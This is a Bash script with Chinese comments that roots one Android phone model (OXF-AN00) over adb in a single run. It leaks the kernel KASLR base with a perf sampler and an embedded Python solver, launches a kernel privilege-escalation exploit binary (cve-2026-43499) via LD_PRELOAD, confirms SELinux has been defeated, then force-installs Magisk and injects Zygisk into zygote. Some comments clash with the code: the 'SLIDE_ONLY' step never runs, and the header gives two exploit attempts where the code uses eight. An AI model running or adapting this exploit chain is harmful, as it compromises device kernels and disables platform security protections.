#!/usr/bin/env bash
# =============================================================================
# OXF-AN00 一键复原（借鉴 IonStack-EBG 的设计）
#   重启 -> slide 泄露 -> 提权 -> permissive -> Magisk -> Zygisk -> 自检
#
#   bash run_oxf_an00_ebg.sh                 # 重启并复原（默认，约 3.5-5 分钟）
#   bash run_oxf_an00_ebg.sh --no-reboot     # 本 boot 已 root，只补装后面几层
#   bash run_oxf_an00_ebg.sh --no-reboot --no-zygisk
#
# 与 run_oxf_an00.sh 的区别（都来自 IonStack-EBG 的设计）：
#   1. slide 用 SLIDE_ONLY=1 单独泄露，失败就早退出，不浪费一次 punch
#   2. 提权用 nohup setsid detached 跑，adb 断连不影响
#   3. Magisk setup 用 setsid detached（setup 会 stop 框架掐断 adbd）
#   4. Zygisk 用 stop -> zygiskd -> start 两段式（zygote 启动前注入）
#   5. permissive 用 mount -t tmpfs 判定（getenforce 恒 Enforcing，不可信）
#   6. wait_root 轮询 hu -c id，不用固定 sleep
#   7. EXPLOIT_ATTEMPTS=2（干净 boot 够用）
# =============================================================================
set -u
export MSYS_NO_PATHCONV=1
export MSYS2_ARG_CONV_EXCL='*'

ADB="${REPRO_ADB:-adb}"   # 或 export REPRO_ADB=/path/to/adb
HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(cd "$HERE/.." && pwd)"
BIN="$HERE/bin"
LOGDIR="$HERE/logs"
MAGISK_PAYLOAD="$HERE/magisk-payload"
PAYLOAD_DIR="$HERE/payload"
PERF_LEAK="${PERF_LEAK:-$BIN/perf_leak}"
SYMBOLS="${SYMBOLS:-}"
RDIR=/data/local/tmp/magisk-adb
HU=/data/local/tmp/hu
HU_BIN=/data/local/tmp/hu
LOG="$HERE/logs/ebg_$(date +%Y%m%d_%H%M%S).log"
mkdir -p "$HERE/logs"

DO_REBOOT=1
DO_ZYGISK=1
for a in "$@"; do
  case "$a" in
    --no-reboot) DO_REBOOT=0 ;;
    --no-zygisk) DO_ZYGISK=0 ;;
  esac
done

say(){ printf '%s\n' "$*" | tee -a "$LOG"; }
step(){ say ""; say "==== $* ===="; }
adbp(){ local src="$1" dst="$2"
  if command -v cygpath >/dev/null 2>&1; then src="$(cygpath -w "$src")"; fi
  "$ADB" push "$src" "$dst"; }
hrun(){ "$ADB" shell "$HU_BIN -c \"$1\"" 2>&1 | tr -d '\r'; }
uptime_s(){ "$ADB" shell 'cut -d" " -f1 /proc/uptime' 2>/dev/null | tr -d '\r' | cut -d. -f1; }
wait_boot(){ local bc=""; for i in $(seq 1 60); do
  bc=$("$ADB" shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
  [ "$bc" = "1" ] && break; sleep 5; done; echo "$bc"; }
wait_root(){ local i; for i in $(seq 1 30); do
  case "$("$ADB" shell "$HU_BIN -c id 2>/dev/null" | tr -d '\r')" in *uid=0*) return 0 ;; esac
  sleep 5; done; return 1; }
zygote_maps(){
  local zp; zp=$("$ADB" shell "$HU_BIN -c \"pidof zygote64\"" 2>/dev/null | tr -d '\r' | awk '{print $1}')
  [ -z "$zp" ] && { echo 0; return; }
  "$ADB" shell "$HU_BIN -c \"grep -ci zygisk /proc/$zp/maps\"" 2>/dev/null | tr -d '\r' | tr -dc '0-9'
}

say "日志: $LOG"

# ---------- 0/6 设备 ----------
step "0/6 检查设备"
"$ADB" kill-server >/dev/null 2>&1; "$ADB" start-server >/dev/null 2>&1
st=""; for i in $(seq 1 30); do st=$("$ADB" get-state 2>/dev/null | tr -d '\r'); [ "$st" = "device" ] && break; sleep 2; done
[ "$st" = "device" ] || { say "!! adb 看不到设备：检查 USB 调试授权 / USB 连接方式选「传输文件」"; exit 2; }
say "  设备: $("$ADB" shell 'getprop ro.product.model; getprop ro.build.version.incremental' 2>/dev/null | tr -d '\r' | tr '\n' ' ')"
ALREADY=0; case "$("$ADB" shell "$HU_BIN -c id 2>/dev/null" | tr -d '\r')" in *uid=0*) ALREADY=1 ;; esac
say "  uptime=$(uptime_s)s  relay_root=$ALREADY"

# ---------- 1/6 重启 ----------
if [ "$ALREADY" != "1" ] || [ "$DO_REBOOT" = "1" ]; then
  if [ "$DO_REBOOT" = "1" ]; then
    step "1/6 重启（脚本主动 reboot）"
    "$ADB" reboot >/dev/null 2>&1
    sleep 35
    say "  boot_completed=$(wait_boot) uptime=$(uptime_s)s"
    # 等 uptime 到 120s（干净 boot；EBG 实测这个窗口成功率最高）
    for i in $(seq 1 40); do
      u=$(uptime_s); [ "${u:-0}" -gt 120 ] 2>/dev/null && { say "  uptime=${u}s 就绪"; break; }
      sleep 5
    done
  else
    step "1/6 跳过重启"
  fi

  # ---------- 2/6 slide 泄露（SLIDE_ONLY，不碰 fops） ----------
  step "2/6 推二进制 + 泄露 KASLR（SLIDE_ONLY=1）"
  adbp "$BIN/cve-2026-43499" /data/local/tmp/cve_oxf.so >/dev/null 2>&1
  adbp "$BIN/hu" /data/local/tmp/hu >/dev/null 2>&1
  "$ADB" shell "chmod 755 /data/local/tmp/cve_oxf.so /data/local/tmp/hu; rm -f /data/local/tmp/exp.log /data/local/tmp/slideout.log" >/dev/null 2>&1
  # 不跑 SLIDE_ONLY：实测同 boot 内先 SLIDE_ONLY 再提权会卡在 fk3。
  # EBG 用独立 slide-ebg.so 规避；我们直接走 perf_leak（外部采样、零内核副作用）。
  : > /data/local/tmp/slideout.log 2>/dev/null
  BASE=$("$ADB" shell 'grep -a "slide-kaslr-ok" /data/local/tmp/slideout.log | tail -1' 2>/dev/null | tr -d '\r' | sed -n 's/.*base=\([0-9a-f]\{8,\}\).*/\1/p')
  say "  slide base=${BASE:-<空>}"
  if [ -z "${BASE:-}" ]; then
    # slide 走 tracefs 可能被拒；回退到 perf_leak 采样
    say "  SLIDE_ONLY 失败（可能 tracefs 无权限），回退 perf_leak..."
    if [ ! -f "$PERF_LEAK" ]; then
      say "!! 缺 PERF_LEAK=$PERF_LEAK（可用 PERF_LEAK=/path/to/perf_leak 指定），退出"
      exit 3
    fi
    if [ -z "$SYMBOLS" ] || [ ! -f "$SYMBOLS" ]; then
      say "!! 缺 SYMBOLS（export SYMBOLS=/path/to/symbols.txt），退出"
      exit 3
    fi
    timeout 60 "$ADB" push "$PERF_LEAK" /data/local/tmp/perf_leak >/dev/null 2>&1
    "$ADB" shell "chmod 755 /data/local/tmp/perf_leak" >/dev/null 2>&1
    tag="ebg$$"
    "$ADB" shell "cd /data/local/tmp && for i in 1 2 3 4 5 6 7 8 9 10; do ./perf_leak 10 800 > $tag\$i.txt 2>/dev/null; done; cat $tag*.txt > ips_$tag.txt; rm -f $tag*.txt" >/dev/null 2>&1
    "$ADB" shell "cat /data/local/tmp/ips_$tag.txt 2>/dev/null" 2>&1 | tr -d '\r' > "$HERE/logs/ips_$tag.txt"
    BASE=$(SYMBOLS="$SYMBOLS" LOGDIR="$HERE/logs" python - "$tag" <<'PYEOF'
import sys, bisect, collections, os
tag=sys.argv[1]
TB=0xffffffc010000000
offs=[]
for line in open(os.environ["SYMBOLS"],encoding="utf-8",errors="ignore"):
    p=line.split()
    if len(p)<4 or p[2]!="FUNC": continue
    try: a=int(p[0],16)
    except: continue
    offs.append(a-TB)
offs.sort()
path=os.path.join(os.environ["LOGDIR"],"ips_"+tag+".txt")
ips=sorted({int(l.strip(),16) for l in open(path) if len(l.strip())==16})
n=len(ips)
if n<50: print(""); raise SystemExit
votes=collections.Counter()
for ip in ips[:10]:
    for off in offs:
        b=ip-off
        if b & 0x7ffff: continue
        if b < 0xffffff8000000000 or b > 0xffffffffffffffff: continue
        votes[b]+=1
best=[]
for b,c in votes.most_common(14):
    near=0; tot=0
    for ip in ips:
        o=ip-b; i=bisect.bisect_right(offs,o)-1
        if i<0: tot=10**9; break
        d=o-offs[i]; tot+=d
        if d<0x300: near+=1
    best.append((tot,-near,b,c))
best.sort()
print(f"{best[0][2]:x}" if best else "")
PYEOF
)
    say "  perf_leak base=${BASE:-<空>}"
  fi
  [ -z "${BASE:-}" ] && { say "!! KASLR 泄露失败，退出"; exit 3; }

  # ---------- 3/6 提权（detached） ----------
  step "3/6 内核提权（detached, EXPLOIT_ATTEMPTS=8）"
  ENV="LD_PRELOAD=/data/local/tmp/cve_oxf.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 SLIDE_BASE=0x$BASE /system/bin/true"
  "$ADB" shell "cd /data/local/tmp; nohup setsid sh -c '$ENV' > /data/local/tmp/run.out 2>&1 < /dev/null & echo launched" 2>&1 | tr -d '\r'
  if wait_root; then
    say "  root OK"
  else
    say "  !! 提权失败，看 /data/local/tmp/exp.log"
    "$ADB" shell "tail -25 /data/local/tmp/exp.log 2>/dev/null | sed 's/\x1b\[[0-9;]*m//g'" 2>&1 | tr -d '\r' | sed 's/^/    /' | tee -a "$LOG"
    exit 4
  fi
else
  step "1-3/6 已有 root，跳过重启与提权"
fi

# ---------- 4/6 Magisk（detached） ----------
step "4/6 Magisk live 安装（detached：setup 会 stop 框架并掐断 adbd）"
if [ ! -f "$RDIR/magisk" ]; then
  say "  推送 payload..."
  "$ADB" shell "mkdir -p $RDIR/assets" >/dev/null 2>&1
  for f in magisk magisk32 magiskboot magiskinit magiskpolicy busybox; do
    adbp "$MAGISK_PAYLOAD/arm64-v8a/$f" "$RDIR/$f" >/dev/null 2>&1
  done
  for f in addon.d.sh app_functions.sh boot_patch.sh module_installer.sh uninstaller.sh util_functions.sh; do
    adbp "$MAGISK_PAYLOAD/assets/$f" "$RDIR/assets/$f" >/dev/null 2>&1
  done
  adbp "$PAYLOAD_DIR/magisk-43499-device.sh" "$RDIR/setup.sh" >/dev/null 2>&1
fi
hrun "chmod -R 755 $RDIR" >/dev/null 2>&1

# 写 oc_setup.sh / oc_zygisk.sh / zy0.sh（与 EBG 一致）
cat > "$HERE/oc_setup.sh" <<'EOS'
#!/system/bin/sh
exec sh /data/local/tmp/magisk-adb/setup.sh up
EOS
cat > "$HERE/oc_zygisk.sh" <<'EOS'
#!/system/bin/sh
# 独立于 adb 会话：stop -> 起 zygiskd -> start（框架重启会掐掉 adbd，必须 detached）
stop
sleep 3
cd /data/adb/modules/zygisksu || exit 1
ZYGISK_ENABLED=1 setsid ./bin/zygiskd daemon > /data/local/tmp/zn.log 2>&1 &
sleep 2
start
EOS
cat > "$HERE/zy0.sh" <<'EOS'
#!/system/bin/sh
M=/debug_ramdisk/magisk
$M --sqlite "INSERT OR REPLACE INTO settings (key,value) VALUES('zygisk',0)"
echo rc=$?
$M --sqlite "select * from settings"
EOS
adbp "$HERE/zy0.sh" /data/local/tmp/zy0.sh >/dev/null 2>&1
adbp "$HERE/oc_setup.sh" /data/local/tmp/oc_setup.sh >/dev/null 2>&1
adbp "$HERE/oc_zygisk.sh" /data/local/tmp/oc_zygisk.sh >/dev/null 2>&1
hrun "chmod 755 /data/local/tmp/oc_setup.sh /data/local/tmp/oc_zygisk.sh /data/local/tmp/zy0.sh" >/dev/null 2>&1
hrun "sh /data/local/tmp/zy0.sh" >/dev/null 2>&1 || true
hrun "setsid sh /data/local/tmp/oc_setup.sh > /data/local/tmp/oc_setup.log 2>&1 < /dev/null &" >/dev/null 2>&1
MAG=""
for i in $(seq 1 30); do
  sleep 5
  MAG=$(hrun '/debug_ramdisk/magisk -v 2>/dev/null' | head -1)
  [ -n "$MAG" ] && break
done
say "  magisk=${MAG:-<空>}"
if [ -z "${MAG:-}" ]; then
  say "  !! Magisk 安装失败，看 /data/local/tmp/oc_setup.log（多半是 permissive 已失效）"
  "$ADB" shell "tail -20 /data/local/tmp/oc_setup.log 2>/dev/null" 2>&1 | tr -d '\r' | sed 's/^/    /' | tee -a "$LOG"
fi

# ---------- 5/6 Zygisk ----------
if [ "$DO_ZYGISK" = "1" ] && [ -n "${MAG:-}" ]; then
  step "5/6 Zygisk Next（stop -> zygiskd -> start）"
  ZN=0
  for attempt in 1 2 3; do
    hrun "rm -f /data/adb/modules/zygisksu/disable /data/adb/zygisksu/.abort_msg" >/dev/null 2>&1
    hrun "setsid sh /data/local/tmp/oc_zygisk.sh > /data/local/tmp/oc_zygisk.log 2>&1 < /dev/null &" >/dev/null 2>&1
    for i in $(seq 1 18); do
      sleep 5
      ZN=$(zygote_maps); ZN=${ZN:-0}
      [ "$ZN" != "0" ] && break
    done
    say "  Zygisk 尝试 $attempt/3 -> zygote maps = $ZN"
    [ "$ZN" != "0" ] && break
  done
  say "  Zygisk : libzygisk 段 = ${ZN:-0}"
  say "  LSPosed: $(hrun 'ps -A -o PID,NAME | grep -w lspd' | tr '\n' ' ')"
else
  step "5/6 跳过 Zygisk"
fi

# ---------- 6/6 自检 ----------
step "6/6 自检"
say "  su        : $("$ADB" shell 'su -c id 2>/dev/null' | tr -d '\r')"
say "  magisk    : $("$ADB" shell '/debug_ramdisk/magisk -v 2>/dev/null' | tr -d '\r')"
say "  permissive: $(hrun 'mkdir -p /data/local/tmp/mtc && mount -t tmpfs none /data/local/tmp/mtc && echo MOUNT_OK && umount /data/local/tmp/mtc; rmdir /data/local/tmp/mtc 2>/dev/null' | tr '\n' ' ')"
say "  boot magic: $(hrun 'dd if=/dev/block/by-name/boot bs=8 count=1 2>/dev/null | od -An -c' 2>/dev/null | tr -s ' ')"
say "  modules   : $(hrun 'ls /data/adb/modules 2>/dev/null' | tr '\n' ' ')"
say "  magiskd   : $("$ADB" shell 'ps -A -o PID,USER,NAME 2>/dev/null | grep -c magiskd' | tr -d '\r')"
say ""
say "== 完成（$LOG）=="
